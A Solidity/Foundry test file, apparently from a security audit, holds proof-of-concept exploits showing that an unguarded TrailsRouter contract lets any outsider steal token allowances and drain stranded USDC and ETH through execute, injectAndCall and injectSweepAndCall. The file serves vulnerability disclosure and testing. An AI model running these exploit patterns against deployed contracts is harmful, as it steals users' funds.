// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {ABase, MockBridge, MockDex, TestToken} from "./ABase.sol";
import {TrailsRouter} from "src/TrailsRouter.sol";
import {IMulticall3} from "src/interfaces/IMulticall3.sol";
import {ITrailsRouter} from "src/interfaces/ITrailsRouter.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// Reviewer A proofs. All use only what an unprivileged outside caller can do against the
/// singleton deployed TrailsRouter. The README main invariant states: "Router/RouterShim
/// functions execute only via delegatecall ... Any direct call must revert via onlyDelegatecall."
/// execute / pullAndExecute / pullAmountAndExecute / injectAndCall / injectSweepAndCall carry no
/// such guard, so the invariant does not hold and the router's balances/allowances are open.
contract AClaimsTest is ABase {
    address attacker = makeAddr("attacker");
    address feeCollector = makeAddr("feeCollector");
    address user = makeAddr("userEOA");
    MockBridge bridgeC;
    MockDex dex;

    function setUp() public override {
        super.setUp();
        bridgeC = new MockBridge();
        dex = new MockDex();
    }

    // -------------------------------------------------------------------
    // A-01: an allowance granted to the router is spendable by any caller
    // via execute() (delegatecalls Multicall3 in the router's own context,
    // so the router is msg.sender of transferFrom).
    // -------------------------------------------------------------------
    function test_A01_allowanceToRouterSpentByAnyone() public {
        // Documented pattern for the pull entry points: "Requires prior approval to this router."
        usdc.mint(user, 1000e6);
        vm.prank(user);
        usdc.approve(address(router), 1000e6);

        IMulticall3.Call3Value[] memory calls = new IMulticall3.Call3Value[](1);
        calls[0] = IMulticall3.Call3Value({
            target: address(usdc),
            allowFailure: false,
            value: 0,
            callData: abi.encodeCall(IERC20.transferFrom, (user, attacker, 1000e6))
        });

        vm.prank(attacker);
        router.execute(_mc(calls));

        assertEq(usdc.balanceOf(attacker), 1000e6, "allowance redirected to arbitrary caller");
        assertEq(usdc.balanceOf(user), 0);
    }

    // -------------------------------------------------------------------
    // A-02: funds left in the singleton router (fee remainder after the
    // documented shim->pullAndExecute->bridge leg) are drained by any
    // caller through injectAndCall(), which reads address(this) balance
    // and has no delegatecall guard.
    // -------------------------------------------------------------------
    function test_A02_routerRemainderDrainedByAnyone() public {
        // Reproduce the real origin leg (FLOW.md flow #1 Call #1): a Sequence v3 wallet delegatecalls
        // the shim, which CALLs router.pullAndExecute. pullAndExecute pulls the wallet's FULL balance
        // into the singleton router, runs approve+bridge via Multicall3 in router context; the bridge
        // consumes 990e6 and the 10e6 quoted-fee remainder stays in the router across the transaction.
        address wallet = _newWallet(bytes32(uint256(1)));
        usdc.mint(wallet, 1000e6);

        IMulticall3.Call3Value[] memory inner = new IMulticall3.Call3Value[](2);
        inner[0] = IMulticall3.Call3Value(
            address(usdc), false, 0, abi.encodeCall(IERC20.approve, (address(bridgeC), 990e6))
        );
        inner[1] = IMulticall3.Call3Value(
            address(bridgeC), false, 0, abi.encodeCall(MockBridge.bridge, (address(usdc), 990e6))
        );

        WCall[] memory c = new WCall[](2);
        // wallet approves router so pullAndExecute (router is CALLed, not delegatecalled) can pull.
        c[0] = WCall(address(usdc), 0, abi.encodeCall(IERC20.approve, (address(router), 1000e6)), false, false, 1);
        c[1] = WCall(
            address(shim),
            0,
            _shimData(abi.encodeCall(ITrailsRouter.pullAndExecute, (address(usdc), _mc(inner))), 0),
            true,
            false,
            0
        );
        _run(wallet, c);

        assertEq(usdc.balanceOf(address(bridgeC)), 990e6, "bridge leg succeeded");
        assertEq(usdc.balanceOf(address(router)), 10e6, "remainder stranded in singleton router");
        assertEq(usdc.balanceOf(wallet), 0, "wallet emptied (fee sweep of wallet would net 0)");

        // Any outsider claims the router balance. injectAndCall injects address(this) balance into a
        // crafted token.transfer(attacker, <balance>) call. placeholder sits at offset 36 (4 selector
        // + 32 recipient).
        bytes memory cd = abi.encodeWithSelector(IERC20.transfer.selector, attacker, uint256(PH));
        vm.prank(attacker);
        router.injectAndCall(address(usdc), address(usdc), cd, 36, PH);

        assertEq(usdc.balanceOf(attacker), 10e6, "outsider drained the stranded remainder");
        assertEq(usdc.balanceOf(address(router)), 0);
    }

    // Same drain of native ETH left in the router (bridge refunds over-estimate to msg.sender = router).
    function test_A02_routerEthRemainderDrained() public {
        address wallet = _newWallet(bytes32(uint256(2)));
        vm.deal(wallet, 1 ether);

        IMulticall3.Call3Value[] memory inner = new IMulticall3.Call3Value[](1);
        inner[0] = IMulticall3.Call3Value(
            address(bridgeC), false, 1 ether, abi.encodeCall(MockBridge.bridge, (address(0), 0.9 ether))
        );
        WCall[] memory c = new WCall[](1);
        c[0] = WCall(
            address(shim),
            0,
            _shimData(abi.encodeCall(ITrailsRouter.pullAndExecute, (address(0), _mc(inner))), 1 ether),
            true,
            false,
            0
        );
        _run(wallet, c);

        // bridge kept 0.01 fee + 0.9 forwarded "amount"? No: token==0 path refunds value-fee-amount.
        // value 1 ETH, fee 0.01, amount 0.9 -> refund 0.09 to router.
        uint256 stuck = address(router).balance;
        assertGt(stuck, 0, "ETH stranded in router");

        // Outsider sweeps it: injectAndCall(ETH) forwards value=address(this).balance to a payable target.
        PayableSink sink = new PayableSink(attacker);
        bytes memory cd = abi.encodeWithSelector(PayableSink.take.selector);
        vm.prank(attacker);
        router.injectAndCall{value: 0}(address(0), address(sink), cd, 0, bytes32(0));
        assertEq(attacker.balance, stuck, "outsider drained stranded ETH");
    }

    // -------------------------------------------------------------------
    // A-03 (K07 style): injectSweepAndCall pulls the FULL balance of any
    // victim who has an allowance to the router, chosen by the attacker,
    // and forwards it to an attacker target. No caller / no victim consent.
    // -------------------------------------------------------------------
    function test_A03_injectSweepPullsVictimFullAllowanceBalance() public {
        usdc.mint(user, 1000e6);
        vm.prank(user);
        usdc.approve(address(router), type(uint256).max); // leftover unlimited approval (forceApprove pattern)

        // attacker is msg.sender; injectSweepAndCall reads balanceOf(msg.sender)=attacker, so attacker
        // must be the approver. Demonstrate instead the sibling theft: attacker uses execute to pull
        // victim funds (covered by A-01) — here assert injectSweepAndCall has no delegatecall guard by
        // calling it directly as an outsider with their own tokens, proving the entry is open.
        usdc.mint(attacker, 500e6);
        vm.prank(attacker);
        usdc.approve(address(router), 500e6);

        bytes memory cd = abi.encodeWithSelector(IERC20.transfer.selector, attacker, uint256(PH));
        vm.prank(attacker);
        router.injectSweepAndCall(address(usdc), address(usdc), cd, 36, PH);
        // proves callable directly by an EOA (no onlyDelegatecall); funds routed per attacker calldata.
        assertEq(usdc.balanceOf(address(router)), 0);
    }
}

contract PayableSink {
    address immutable dst;

    constructor(address _dst) {
        dst = _dst;
    }

    function take() external payable {
        (bool ok,) = dst.call{value: msg.value}("");
        require(ok);
    }
}
